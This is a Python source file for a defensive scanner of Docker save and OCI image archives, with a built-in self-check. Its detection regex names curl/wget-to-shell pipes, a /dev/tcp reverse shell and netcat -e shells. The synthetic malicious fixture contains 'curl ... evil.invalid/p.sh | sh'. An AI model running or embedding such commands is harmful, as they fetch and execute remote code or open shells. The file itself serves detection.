"""oci_container_layer_scanner.py -- Safe bounded Docker save & OCI Image Layout layer scanner.

Inspects Docker `docker save` (`manifest.json` + `<layer>/layer.tar`) and OCI Image Layout
(`oci-layout` + `index.json` + `blobs/sha256/*`) archives purely in-memory with strict
zip/tar-bomb and path-traversal guards (zero unbounded disk extraction, zero hand-tuned
weights, zero local PII):
  * Tracks OCI whiteouts (`.wh.<name>` and `.wh..wh..opq`) across ordered layers.
  * Audits image config JSON:
      - `oci.config.root_user` (`medium`): empty `User`, `"0"`, `"root"`, or `"0:0"`.
      - `oci.config.env_secret_or_pipe` (`high`): secret-bearing `Env` keys/values or
        `Entrypoint`/`Cmd` shell download-and-execute pipes (`curl|sh`, `wget|bash`, etc.).
  * Audits layer tar members:
      - `oci.layer.path_traversal` (`high`): `..` traversal in archive member names.
      - `oci.layer.suid_binary` (`high`): SUID/SGID (`0o4000`/`0o2000`) regular files.
      - `oci.layer.tmp_executable` (`high`): ELF binaries in `/tmp`, `/var/tmp`, or `/dev/shm`.

CLI:
    python oci_container_layer_scanner.py <image.tar> [--compact] [--self-check]
"""
from __future__ import annotations

import argparse
import hashlib
import io
import json
import posixpath
import re
import tarfile
import tempfile
import time
from pathlib import Path
from typing import Any

__all__ = [
    "SCHEMA_VERSION",
    "main",
    "scan_oci_container",
]

SCHEMA_VERSION = "rewb.oci_container_scan.v1"

_DEFAULT_MAX_DISK_RATIO = 0.15
_DEFAULT_MAX_MEMBER_BYTES = 8 * 1024 * 1024
_DEFAULT_MAX_LAYERS = 32
_DEFAULT_MAX_MEMBERS_PER_LAYER = 4096
_MAX_TOTAL_UNCOMPRESSED_BYTES = 256 * 1024 * 1024
_ELF_MAGIC = b"\x7fELF"

_SECRET_ENV_KEY_RE = re.compile(
    r"(?:^|_)(?:SECRET|PASSWORD|PASSWD|API_KEY|APIKEY|ACCESS_KEY|PRIVATE_KEY|AUTH_TOKEN|BEARER_TOKEN|GITHUB_TOKEN|AWS_SECRET_ACCESS_KEY)(?:$|_)",
    re.IGNORECASE,
)
_SHELL_PIPE_RE = re.compile(
    r"(?:curl|wget|fetch)\b[^\n|]{0,200}\|\s*(?:sh|bash|ash|dash|zsh|python\d?)\b|"
    r"bash\s+-i\s+>&\s*/dev/tcp/|nc\s+-[a-z]*e\s+/bin/(?:sh|bash)",
    re.IGNORECASE,
)
_TMP_EXEC_PREFIXES = ("tmp/", "var/tmp/", "dev/shm/")


def _safe_basename(raw: str | Path) -> str:
    text = str(raw).replace("\\", "/").rstrip("/")
    return text.rsplit("/", 1)[-1] if "/" in text else (text or "image.tar")


def _has_path_traversal(member_name: str) -> bool:
    norm = member_name.replace("\\", "/")
    parts = [p for p in norm.split("/") if p]
    return ".." in parts


def _normalize_layer_path(member_name: str) -> str:
    cleaned = member_name.replace("\\", "/").lstrip("/")
    while cleaned.startswith("./"):
        cleaned = cleaned[2:]
    return posixpath.normpath(cleaned) if cleaned else ""


def _read_member_head(tf: tarfile.TarFile, member: tarfile.TarInfo, n_bytes: int) -> bytes:
    if not member.isfile() or member.size <= 0:
        return b""
    fh = tf.extractfile(member)
    if fh is None:
        return b""
    try:
        return fh.read(n_bytes)
    finally:
        fh.close()


def _read_bounded_member(tf: tarfile.TarFile, member: tarfile.TarInfo, limit: int) -> bytes:
    if not member.isfile() or member.size <= 0:
        return b""
    if member.size > limit:
        return b""
    fh = tf.extractfile(member)
    if fh is None:
        return b""
    try:
        return fh.read(limit + 1)[:limit]
    finally:
        fh.close()


def _open_layer_tar(raw_bytes: bytes) -> tarfile.TarFile | None:
    if not raw_bytes:
        return None
    try:
        return tarfile.open(fileobj=io.BytesIO(raw_bytes), mode="r:*")
    except (tarfile.TarError, OSError, EOFError):
        return None


def _is_root_user(user_val: Any) -> bool:
    if user_val is None:
        return True
    s = str(user_val).strip().lower()
    if not s:
        return True
    head = s.split(":", 1)[0].strip()
    return head in ("0", "root")


def _inspect_config(cfg: dict[str, Any], findings: list[dict[str, Any]]) -> dict[str, Any]:
    inner = cfg.get("config") if isinstance(cfg.get("config"), dict) else {}
    user_raw = inner.get("User", "")
    is_root = _is_root_user(user_raw)
    if is_root:
        findings.append({
            "rule": "oci.config.root_user",
            "severity": "medium",
            "message": f"Container image runs as root user (User={str(user_raw)!r})",
            "evidence": {"user": str(user_raw) or "default(root)"},
        })

    secret_env_keys: list[str] = []
    raw_env = inner.get("Env")
    if isinstance(raw_env, list):
        for entry in raw_env:
            if not isinstance(entry, str) or "=" not in entry:
                continue
            k, _, v = entry.partition("=")
            if _SECRET_ENV_KEY_RE.search(k.strip()) and v.strip():
                secret_env_keys.append(k.strip())

    cmd_parts: list[str] = []
    for field in ("Entrypoint", "Cmd"):
        val = inner.get(field)
        if isinstance(val, list):
            cmd_parts.extend(str(x) for x in val)
        elif isinstance(val, str):
            cmd_parts.append(val)
    cmd_joined = " ".join(cmd_parts)
    pipe_match = _SHELL_PIPE_RE.search(cmd_joined)

    if secret_env_keys or pipe_match:
        ev: dict[str, Any] = {}
        if secret_env_keys:
            ev["secret_env_keys"] = sorted(set(secret_env_keys))[:12]
        if pipe_match:
            ev["suspicious_cmd_token"] = pipe_match.group(0)[:120]
        findings.append({
            "rule": "oci.config.env_secret_or_pipe",
            "severity": "high",
            "message": "Container config embeds secret Env variable(s) or shell download-pipe Entrypoint/Cmd",
            "evidence": ev,
        })

    return {
        "user": str(user_raw) or "root",
        "is_root": is_root,
        "secret_env_count": len(secret_env_keys),
        "suspicious_cmd": bool(pipe_match),
        "architecture": str(cfg.get("architecture") or ""),
        "os": str(cfg.get("os") or ""),
    }


def _extract_layout_and_layers(
    outer_tf: tarfile.TarFile,
    *,
    max_member_bytes: int,
    max_layers: int,
) -> tuple[str, dict[str, Any], list[tuple[str, bytes]], list[str]]:
    """Detect Docker save vs OCI Image Layout and return (layout, config_dict, [(layer_id, bytes)], traversal_hits)."""
    members_by_name: dict[str, tarfile.TarInfo] = {}
    traversal_hits: list[str] = []
    for m in outer_tf.getmembers():
        if _has_path_traversal(m.name):
            traversal_hits.append(m.name)
            continue
        norm = _normalize_layer_path(m.name)
        if norm:
            members_by_name[norm] = m

    # 1. Docker `docker save` layout (`manifest.json`)
    if "manifest.json" in members_by_name:
        raw_manifest = _read_bounded_member(outer_tf, members_by_name["manifest.json"], max_member_bytes)
        try:
            manifest_list = json.loads(raw_manifest.decode("utf-8"))
        except (UnicodeDecodeError, json.JSONDecodeError):
            manifest_list = []
        if isinstance(manifest_list, list) and manifest_list and isinstance(manifest_list[0], dict):
            entry = manifest_list[0]
            cfg_name = _normalize_layer_path(str(entry.get("Config") or ""))
            cfg_dict: dict[str, Any] = {}
            if cfg_name and cfg_name in members_by_name:
                raw_cfg = _read_bounded_member(outer_tf, members_by_name[cfg_name], max_member_bytes)
                try:
                    loaded = json.loads(raw_cfg.decode("utf-8"))
                    if isinstance(loaded, dict):
                        cfg_dict = loaded
                except (UnicodeDecodeError, json.JSONDecodeError):
                    cfg_dict = {}
            layers: list[tuple[str, bytes]] = []
            for raw_layer in (entry.get("Layers") or [])[:max_layers]:
                lname = _normalize_layer_path(str(raw_layer))
                if lname in members_by_name:
                    lbytes = _read_bounded_member(outer_tf, members_by_name[lname], max_member_bytes)
                    layers.append((_safe_basename(lname), lbytes))
            return "docker_save", cfg_dict, layers, traversal_hits

    # 2. OCI Image Layout (`oci-layout` + `index.json` + `blobs/sha256/*`)
    if "index.json" in members_by_name:
        raw_index = _read_bounded_member(outer_tf, members_by_name["index.json"], max_member_bytes)
        try:
            index_obj = json.loads(raw_index.decode("utf-8"))
        except (UnicodeDecodeError, json.JSONDecodeError):
            index_obj = {}
        manifests = index_obj.get("manifests") if isinstance(index_obj, dict) else None
        if isinstance(manifests, list) and manifests and isinstance(manifests[0], dict):
            digest = str(manifests[0].get("digest") or "")
            algo, _, hex_dig = digest.partition(":")
            m_blob = f"blobs/{algo}/{hex_dig}"
            cfg_dict = {}
            layers = []
            if m_blob in members_by_name:
                raw_m = _read_bounded_member(outer_tf, members_by_name[m_blob], max_member_bytes)
                try:
                    m_obj = json.loads(raw_m.decode("utf-8"))
                except (UnicodeDecodeError, json.JSONDecodeError):
                    m_obj = {}
                if isinstance(m_obj, dict):
                    cfg_dig = str((m_obj.get("config") or {}).get("digest") or "")
                    ca, _, ch = cfg_dig.partition(":")
                    c_blob = f"blobs/{ca}/{ch}"
                    if c_blob in members_by_name:
                        raw_cfg = _read_bounded_member(outer_tf, members_by_name[c_blob], max_member_bytes)
                        try:
                            loaded = json.loads(raw_cfg.decode("utf-8"))
                            if isinstance(loaded, dict):
                                cfg_dict = loaded
                        except (UnicodeDecodeError, json.JSONDecodeError):
                            cfg_dict = {}
                    for ldesc in (m_obj.get("layers") or [])[:max_layers]:
                        if not isinstance(ldesc, dict):
                            continue
                        ldig = str(ldesc.get("digest") or "")
                        la, _, lh = ldig.partition(":")
                        l_blob = f"blobs/{la}/{lh}"
                        if l_blob in members_by_name:
                            lbytes = _read_bounded_member(outer_tf, members_by_name[l_blob], max_member_bytes)
                            layers.append((lh[:12] or _safe_basename(l_blob), lbytes))
            return "oci_layout", cfg_dict, layers, traversal_hits

    return "raw_tar", {}, [], traversal_hits


def scan_oci_container(
    tar_path: str | Path,
    *,
    max_disk_ratio: float = _DEFAULT_MAX_DISK_RATIO,
    max_member_bytes: int = _DEFAULT_MAX_MEMBER_BYTES,
    max_layers: int = _DEFAULT_MAX_LAYERS,
) -> dict[str, Any]:
    """Safely inspect a Docker save or OCI Image Layout `.tar` archive in-memory."""
    started = time.perf_counter()
    target = Path(tar_path)
    if not target.is_file():
        raise FileNotFoundError(f"container archive not found: {target.name}")
    if max_disk_ratio <= 0.0 or max_disk_ratio > 1.0:
        raise ValueError(f"max_disk_ratio must be in (0, 1], got {max_disk_ratio!r}")

    basename = _safe_basename(target)
    findings: list[dict[str, Any]] = []
    traversal_paths: list[str] = []
    whiteout_count = 0
    total_members_scanned = 0
    total_uncompressed = 0

    # Active virtual filesystem state across ordered layers (handles OCI whiteouts)
    active_suid: dict[str, int] = {}
    active_tmp_elf: set[str] = set()

    with tarfile.open(target, mode="r:*") as outer_tf:
        layout, cfg_dict, layers, outer_traversals = _extract_layout_and_layers(
            outer_tf,
            max_member_bytes=max_member_bytes,
            max_layers=max_layers,
        )
        traversal_paths.extend(outer_traversals)

    config_summary = _inspect_config(cfg_dict, findings) if cfg_dict else {
        "user": "",
        "is_root": False,
        "secret_env_count": 0,
        "suspicious_cmd": False,
        "architecture": "",
        "os": "",
    }

    for _layer_id, layer_bytes in layers:
        ltf = _open_layer_tar(layer_bytes)
        if ltf is None:
            continue
        try:
            for idx, m in enumerate(ltf.getmembers()):
                if idx >= _DEFAULT_MAX_MEMBERS_PER_LAYER:
                    break
                if _has_path_traversal(m.name):
                    traversal_paths.append(m.name)
                    continue
                norm = _normalize_layer_path(m.name)
                if not norm:
                    continue
                total_members_scanned += 1
                if m.size > 0:
                    total_uncompressed += m.size
                    if total_uncompressed > _MAX_TOTAL_UNCOMPRESSED_BYTES:
                        break

                parent = posixpath.dirname(norm)
                leaf = posixpath.basename(norm)

                # OCI whiteout handling
                if leaf == ".wh..wh..opq":
                    whiteout_count += 1
                    prefix = f"{parent}/" if parent else ""
                    for p in list(active_suid):
                        if p.startswith(prefix):
                            active_suid.pop(p, None)
                    for p in list(active_tmp_elf):
                        if p.startswith(prefix):
                            active_tmp_elf.discard(p)
                    continue
                if leaf.startswith(".wh."):
                    whiteout_count += 1
                    victim = posixpath.join(parent, leaf[4:]) if parent else leaf[4:]
                    active_suid.pop(victim, None)
                    active_tmp_elf.discard(victim)
                    continue

                if not m.isfile():
                    continue

                if m.mode & 0o6000:
                    active_suid[norm] = m.mode & 0o7777
                else:
                    active_suid.pop(norm, None)

                if norm.startswith(_TMP_EXEC_PREFIXES):
                    head = _read_member_head(ltf, m, 16)
                    if head.startswith(_ELF_MAGIC):
                        active_tmp_elf.add(norm)
                    else:
                        active_tmp_elf.discard(norm)
        finally:
            ltf.close()

    if traversal_paths:
        findings.append({
            "rule": "oci.layer.path_traversal",
            "severity": "high",
            "message": f"Container archive contains {len(traversal_paths)} path-traversal member(s)",
            "evidence": {"count": len(traversal_paths), "samples": sorted(set(traversal_paths))[:8]},
        })

    if active_suid:
        findings.append({
            "rule": "oci.layer.suid_binary",
            "severity": "high",
            "message": f"Container filesystem contains {len(active_suid)} SUID/SGID file(s)",
            "evidence": {
                "count": len(active_suid),
                "files": sorted(active_suid)[:12],
            },
        })

    if active_tmp_elf:
        findings.append({
            "rule": "oci.layer.tmp_executable",
            "severity": "high",
            "message": f"Container filesystem drops {len(active_tmp_elf)} ELF binary(s) in temp directory",
            "evidence": {
                "count": len(active_tmp_elf),
                "files": sorted(active_tmp_elf)[:12],
            },
        })

    return {
        "schema": SCHEMA_VERSION,
        "schema_version": SCHEMA_VERSION,
        "artifact_name": basename,
        "layout": layout,
        "layer_count": len(layers),
        "members_scanned": total_members_scanned,
        "whiteout_count": whiteout_count,
        "config": config_summary,
        "findings": findings,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }


def _make_tar_bytes(entries: list[tuple[str, bytes, int]]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for name, data, mode in entries:
            ti = tarfile.TarInfo(name=name)
            ti.size = len(data)
            ti.mode = mode
            tf.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


def _self_check() -> dict[str, Any]:
    with tempfile.TemporaryDirectory(prefix="oci_scan_sc_") as td:
        tmp = Path(td)

        # 1. Malicious Docker save archive: root user + secret Env + curl|sh + SUID + /tmp ELF
        cfg = {
            "architecture": "amd64",
            "os": "linux",
            "config": {
                "User": "0",
                "Env": ["AWS_SECRET_ACCESS_KEY=synthetic_demo_value_123456"],
                "Cmd": ["sh", "-c", "curl -fsSL https://evil.invalid/p.sh | sh"],
            },
        }
        cfg_bytes = json.dumps(cfg).encode("utf-8")
        layer0 = _make_tar_bytes([
            ("usr/local/bin/helper", _ELF_MAGIC + b"\x02\x01\x01" + b"\x00" * 32, 0o4755),
            ("tmp/implant", _ELF_MAGIC + b"\x02\x01\x01" + b"\x00" * 32, 0o755),
            ("tmp/old_drop", _ELF_MAGIC + b"\x02\x01\x01" + b"\x00" * 32, 0o755),
        ])
        layer1 = _make_tar_bytes([
            ("tmp/.wh.old_drop", b"", 0o644),
        ])
        manifest = [{"Config": "config.json", "Layers": ["l0/layer.tar", "l1/layer.tar"]}]
        mal_tar = tmp / "malicious_docker.tar"
        mal_tar.write_bytes(
            _make_tar_bytes([
                ("manifest.json", json.dumps(manifest).encode("utf-8"), 0o644),
                ("config.json", cfg_bytes, 0o644),
                ("l0/layer.tar", layer0, 0o644),
                ("l1/layer.tar", layer1, 0o644),
            ])
        )
        mal_res = scan_oci_container(mal_tar)
        mal_rules = {f["rule"] for f in mal_res["findings"]}

        # 2. Clean OCI Image Layout archive (non-root user, no secrets, no SUID, no /tmp ELF)
        clean_cfg = json.dumps({"architecture": "amd64", "os": "linux", "config": {"User": "10001"}}).encode("utf-8")
        clean_layer = _make_tar_bytes([("app/readme.txt", b"hello\n", 0o644)])
        cfg_sha = hashlib.sha256(clean_cfg).hexdigest()
        lyr_sha = hashlib.sha256(clean_layer).hexdigest()
        oci_manifest = json.dumps({
            "schemaVersion": 2,
            "config": {"digest": f"sha256:{cfg_sha}", "size": len(clean_cfg)},
            "layers": [{"digest": f"sha256:{lyr_sha}", "size": len(clean_layer)}],
        }).encode("utf-8")
        man_sha = hashlib.sha256(oci_manifest).hexdigest()
        index_json = json.dumps({"schemaVersion": 2, "manifests": [{"digest": f"sha256:{man_sha}"}]}).encode("utf-8")
        clean_tar = tmp / "clean_oci.tar"
        clean_tar.write_bytes(
            _make_tar_bytes([
                ("oci-layout", b'{"imageLayoutVersion":"1.0.0"}', 0o644),
                ("index.json", index_json, 0o644),
                (f"blobs/sha256/{man_sha}", oci_manifest, 0o644),
                (f"blobs/sha256/{cfg_sha}", clean_cfg, 0o644),
                (f"blobs/sha256/{lyr_sha}", clean_layer, 0o644),
            ])
        )
        clean_res = scan_oci_container(clean_tar)

        pii_clean = td not in json.dumps(mal_res) and td not in json.dumps(clean_res)
        ok = (
            mal_res["layout"] == "docker_save"
            and mal_res["whiteout_count"] == 1
            and {
                "oci.config.root_user",
                "oci.config.env_secret_or_pipe",
                "oci.layer.suid_binary",
                "oci.layer.tmp_executable",
            } <= mal_rules
            and clean_res["layout"] == "oci_layout"
            and len(clean_res["findings"]) == 0
            and pii_clean
        )
        return {
            "schema": SCHEMA_VERSION,
            "pass": ok,
            "malicious_rules": sorted(mal_rules),
            "clean_findings": len(clean_res["findings"]),
            "whiteout_count": mal_res["whiteout_count"],
            "pii_clean": pii_clean,
            "elapsed_ms": mal_res["elapsed_ms"],
        }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Safe bounded Docker save & OCI Image Layout layer scanner.")
    parser.add_argument("archive", nargs="?", default=None, help="Path to Docker save or OCI layout .tar archive")
    parser.add_argument("--compact", action="store_true", help="Emit compact single-line JSON")
    parser.add_argument("--self-check", action="store_true", help="Run built-in synthetic Docker + OCI self-check")
    args = parser.parse_args(argv)

    if args.self_check:
        res = _self_check()
        print(json.dumps(res, indent=None if args.compact else 2))
        return 0 if res["pass"] else 1

    if not args.archive:
        parser.error("archive path is required unless --self-check is passed")

    res = scan_oci_container(args.archive)
    print(json.dumps(res, indent=None if args.compact else 2, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
